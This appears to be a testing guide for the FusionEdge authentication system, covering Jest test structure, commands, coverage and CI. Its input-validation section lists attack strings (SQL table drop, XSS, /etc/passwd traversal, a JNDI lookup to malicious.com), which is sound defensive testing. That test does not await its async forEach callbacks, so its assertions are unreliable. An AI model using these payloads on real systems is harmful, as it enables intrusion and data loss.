# FusionEdge Testing Documentation
**by Clarion Partners**

## Overview

This document provides comprehensive information about testing the FusionEdge authentication system, including unit tests, integration tests, security tests, and continuous integration pipelines.

## Table of Contents

- [Test Architecture](#test-architecture)
- [Test Types](#test-types)
- [Running Tests](#running-tests)
- [Test Coverage](#test-coverage)
- [CI/CD Pipelines](#cicd-pipelines)
- [Security Testing](#security-testing)
- [Writing New Tests](#writing-new-tests)
- [Troubleshooting](#troubleshooting)

## Test Architecture

The testing framework is built on **Jest** with TypeScript support and follows a multi-layer testing approach:

```
tests/
├── unit/                    # Unit tests
│   ├── auth/               # Authentication unit tests
│   └── security-core/      # Core security unit tests
├── integration/            # Integration tests
│   ├── auth/               # Authentication flow tests
│   └── security-core/      # Security integration tests
├── security/               # Security-specific tests
│   ├── auth/               # Authentication security tests
│   └── security-core/      # Core security tests
├── setup/                  # Test setup and configuration
├── fixtures/               # Test data and fixtures
└── mocks/                  # Mock implementations
```

### Test Configuration

- **Jest Config**: `jest.config.js` - Main test configuration
- **TypeScript Config**: `tsconfig.test.json` - Test-specific TypeScript settings
- **Setup Files**: `src/setupTests.ts` - Global test setup

## Test Types

### 1. Unit Tests

**Purpose**: Test individual components in isolation

**Location**: `tests/unit/`

**Key Areas**:
- Authentication Manager
- Active Directory Service
- Cloud Service
- Auth0/Okta Services
- Password Hashing
- Session Management

**Example**:
```typescript
describe('AuthenticationManager', () => {
  test('should authenticate local user with valid credentials', async () => {
    const result = await authManager.authenticate('local', {
      username: 'testuser',
      password: 'password123'
    })
    
    expect(result.success).toBe(true)
    expect(result.user?.username).toBe('testuser')
  })
})
```

### 2. Integration Tests

**Purpose**: Test complete authentication flows and component interactions

**Location**: `tests/integration/`

**Key Scenarios**:
- Complete user lifecycle (registration → authentication → logout)
- Multi-provider authentication switching
- Session management across components
- Error handling and recovery
- Concurrent session handling

**Example**:
```typescript
test('should handle complete user registration and authentication flow', async () => {
  // Step 1: Create user account
  const userCreated = await authManager.createLocalUser('integrationuser', 'password123', ['user'])
  expect(userCreated).toBe(true)

  // Step 2: Authenticate user
  const authResult = await authManager.authenticate('local', {
    username: 'integrationuser',
    password: 'password123'
  })
  expect(authResult.success).toBe(true)

  // Step 3: Verify session is active
  expect(authManager.isAuthenticated()).toBe(true)
})
```

### 3. Security Tests

**Purpose**: Validate security measures and identify vulnerabilities

**Location**: `tests/security/`

**Key Areas**:
- Password security and hashing
- Session security and hijacking prevention
- Input validation and injection prevention
- Timing attack prevention
- Memory security
- Rate limiting

**Example**:
```typescript
test('should use bcrypt for password hashing', async () => {
  const password = 'testPassword123!'
  const hash = await bcrypt.hash(password, 12)
  
  expect(hash).not.toBe(password)
  expect(hash.length).toBeGreaterThan(50)
  
  const isValid = await bcrypt.compare(password, hash)
  expect(isValid).toBe(true)
})
```

## Running Tests

### Prerequisites

```bash
# Install dependencies
npm install

# Install testing dependencies
npm install --save-dev jest @types/jest ts-jest
```

### Test Commands

```bash
# Run all tests
npm test

# Run specific test types
npm run test:unit           # Unit tests only
npm run test:integration    # Integration tests only
npm run test:security       # Security tests only
npm run test:auth          # Authentication tests only

# Run tests with coverage
npm run test:coverage

# Watch mode for development
npm run test:watch

# Run tests with verbose output
npm test -- --verbose

# Run specific test file
npm test -- authentication-manager.test.ts

# Run tests matching pattern
npm test -- --testPathPattern=auth
```

### Test Environment Variables

```bash
# Set test environment
export NODE_ENV=test
export ENTGRADE_TEST_MODE=true

# Mock API endpoints
export ENTGRADE_API_URL=http://localhost:3001
export ENTGRADE_AUTH_URL=http://localhost:3002
```

## Test Coverage

### Coverage Targets

- **Overall Coverage**: > 80%
- **Authentication Module**: > 95%
- **Security Functions**: > 95%
- **Critical Paths**: 100%

### Viewing Coverage Reports

```bash
# Generate coverage report
npm run test:coverage

# View HTML report
open coverage/lcov-report/index.html

# View text summary
cat coverage/coverage-summary.txt
```

### Coverage Configuration

```javascript
// jest.config.js
collectCoverageFrom: [
  'src/**/*.{ts,tsx}',
  '!src/**/*.d.ts',
  '!src/main.ts',
  '!src/setupTests.ts'
],
coverageThreshold: {
  global: {
    branches: 80,
    functions: 80,
    lines: 80,
    statements: 80
  },
  './src/auth/': {
    branches: 95,
    functions: 95,
    lines: 95,
    statements: 95
  }
}
```

## CI/CD Pipelines

### GitHub Actions

**File**: `.github/workflows/ci.yml`

**Pipeline Stages**:
1. Security Scan (npm audit, Snyk)
2. Lint & Code Quality
3. Unit Tests (Node 16.x, 18.x, 20.x)
4. Integration Tests
5. Security Tests
6. Authentication Tests
7. Coverage Report
8. Build (Linux, Windows, macOS)
9. Performance Tests
10. Release (main branch only)

**Triggers**:
- Push to main/develop branches
- Pull requests
- Daily scheduled runs (2 AM UTC)

### CircleCI

**File**: `.circleci/config.yml`

**Features**:
- Parallel job execution
- Caching for faster builds
- Multi-platform builds
- Security scanning
- Performance testing

### Jenkins

**File**: `Jenkinsfile`

**Features**:
- Declarative pipeline
- Parallel stages
- Agent-specific builds
- Post-build notifications
- Artifact archiving

## Security Testing

### Password Security Tests

```typescript
// Test password hashing security
test('should use sufficient salt rounds', async () => {
  const startTime = Date.now()
  const hash = await bcrypt.hash('password', 12)
  const duration = Date.now() - startTime
  
  expect(duration).toBeGreaterThan(1) // Should take time
})

// Test timing attack prevention
test('should have consistent timing for invalid users', async () => {
  const timings = []
  for (let i = 0; i < 5; i++) {
    const startTime = Date.now()
    await authManager.authenticate('local', {
      username: `nonexistent${i}`,
      password: 'anypassword'
    })
    timings.push(Date.now() - startTime)
  }
  
  // Check timing consistency
  const avgTiming = timings.reduce((a, b) => a + b, 0) / timings.length
  const maxVariance = avgTiming * 0.5
  
  timings.forEach(timing => {
    expect(timing).toBeGreaterThan(avgTiming - maxVariance)
    expect(timing).toBeLessThan(avgTiming + maxVariance)
  })
})
```

### Session Security Tests

```typescript
// Test session isolation
test('should maintain session isolation between users', async () => {
  await authManager.createLocalUser('user1', 'password123', ['user'])
  await authManager.createLocalUser('user2', 'password456', ['admin'])

  // Authenticate as user1
  await authManager.authenticate('local', {
    username: 'user1',
    password: 'password123'
  })
  expect(authManager.hasRole('user')).toBe(true)
  expect(authManager.hasRole('admin')).toBe(false)

  // Switch to user2
  await authManager.authenticate('local', {
    username: 'user2',
    password: 'password456'
  })
  expect(authManager.hasRole('admin')).toBe(true)
  expect(authManager.hasRole('user')).toBe(false) // Should not inherit
})
```

### Input Validation Tests

```typescript
// Test injection attack prevention
test('should sanitize input to prevent injection attacks', async () => {
  const maliciousInputs = [
    "'; DROP TABLE users; --",
    '<script>alert("xss")</script>',
    '../../etc/passwd',
    '${jndi:ldap://malicious.com/a}'
  ]

  maliciousInputs.forEach(async (input) => {
    const result = await authManager.authenticate('local', {
      username: input,
      password: 'anypassword'
    })
    expect(result.success).toBe(false)
  })
})
```

## Writing New Tests

### Test File Structure

```typescript
import { describe, expect, test, beforeEach, afterEach, jest } from '@jest/globals'
import { YourComponent } from '../../../src/path/to/component.js'

// Mock dependencies
jest.mock('dependency-name', () => ({
  // Mock implementation
}))

describe('YourComponent', () => {
  let component: YourComponent

  beforeEach(() => {
    // Setup before each test
    component = new YourComponent()
  })

  afterEach(() => {
    // Cleanup after each test
    component.destroy()
    jest.clearAllMocks()
  })

  describe('Feature Group', () => {
    test('should do something specific', async () => {
      // Arrange
      const input = 'test-input'
      
      // Act
      const result = await component.method(input)
      
      // Assert
      expect(result).toBe('expected-output')
    })
  })
})
```

### Testing Guidelines

1. **Arrange-Act-Assert Pattern**: Structure tests clearly
2. **Descriptive Names**: Use clear, descriptive test names
3. **Single Responsibility**: Test one thing per test
4. **Mock External Dependencies**: Isolate units under test
5. **Test Edge Cases**: Include boundary conditions
6. **Test Error Conditions**: Verify error handling
7. **Clean Up**: Properly clean up resources

### Mock Examples

```typescript
// Mock Electron Store
jest.mock('electron-store', () => {
  const mockStore = new Map()
  return jest.fn().mockImplementation(() => ({
    get: jest.fn((key) => mockStore.get(key)),
    set: jest.fn((key, value) => mockStore.set(key, value)),
    delete: jest.fn((key) => mockStore.delete(key)),
    has: jest.fn((key) => mockStore.has(key)),
  }))
})

// Mock bcrypt
jest.mock('bcryptjs', () => ({
  genSalt: jest.fn().mockResolvedValue('test-salt'),
  hash: jest.fn().mockResolvedValue('hashed-password'),
  compare: jest.fn().mockImplementation((password, hash) => {
    return Promise.resolve(password === 'correctPassword')
  })
}))

// Mock fetch
global.fetch = jest.fn()
const mockFetch = fetch as jest.MockedFunction<typeof fetch>

mockFetch.mockResolvedValue({
  ok: true,
  json: async () => ({ result: 'success' })
} as Response)
```

## Troubleshooting

### Common Issues

#### 1. Import/Module Issues

**Problem**: `Cannot find module` errors

**Solution**:
```bash
# Check Jest configuration for module resolution
# Ensure tsconfig.test.json is properly configured
# Use .js extensions in imports for compiled output
```

#### 2. Mock Not Working

**Problem**: Mocks not being applied

**Solution**:
```typescript
// Ensure mocks are defined before imports
jest.mock('module-name')

// Clear mocks between tests
afterEach(() => {
  jest.clearAllMocks()
})
```

#### 3. Async Test Issues

**Problem**: Tests timing out or not waiting for async operations

**Solution**:
```typescript
// Use async/await properly
test('async test', async () => {
  const result = await asyncFunction()
  expect(result).toBeDefined()
})

// Set appropriate timeout
jest.setTimeout(10000) // 10 seconds
```

#### 4. Memory Leaks in Tests

**Problem**: Tests consuming too much memory

**Solution**:
```typescript
// Proper cleanup in afterEach
afterEach(() => {
  component.destroy()
  jest.clearAllMocks()
})

// Avoid creating too many instances
```

### Debug Commands

```bash
# Run tests with debug output
npm test -- --verbose --no-cache

# Run single test file with debug
npm test -- --testPathPattern=specific-test.test.ts --verbose

# Run tests with coverage and debug
npm run test:coverage -- --verbose

# Clear Jest cache
npx jest --clearCache
```

### Performance Optimization

```bash
# Run tests in parallel (default)
npm test -- --maxWorkers=4

# Run tests with faster preset
npm test -- --preset=ts-jest/presets/default-esm

# Skip coverage for faster runs during development
npm test -- --skip-coverage
```

## Test Metrics and Reporting

### Key Metrics

- **Test Count**: Total number of tests
- **Coverage Percentage**: Code coverage metrics
- **Test Duration**: Time to run test suites
- **Flaky Tests**: Tests that fail intermittently
- **Security Test Results**: Vulnerability scan results

### Reporting

- **HTML Coverage Reports**: Visual coverage analysis
- **JUnit XML**: CI/CD integration
- **LCOV**: Coverage data for external tools
- **JSON Reports**: Programmatic access to results

### Quality Gates

- All tests must pass
- Coverage must meet thresholds
- Security tests must pass
- Performance benchmarks must be met
- No high-severity vulnerabilities

---

For more information, see:
- [Jest Documentation](https://jestjs.io/docs/getting-started)
- [Testing Best Practices](https://github.com/goldbergyoni/javascript-testing-best-practices)
- [Security Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)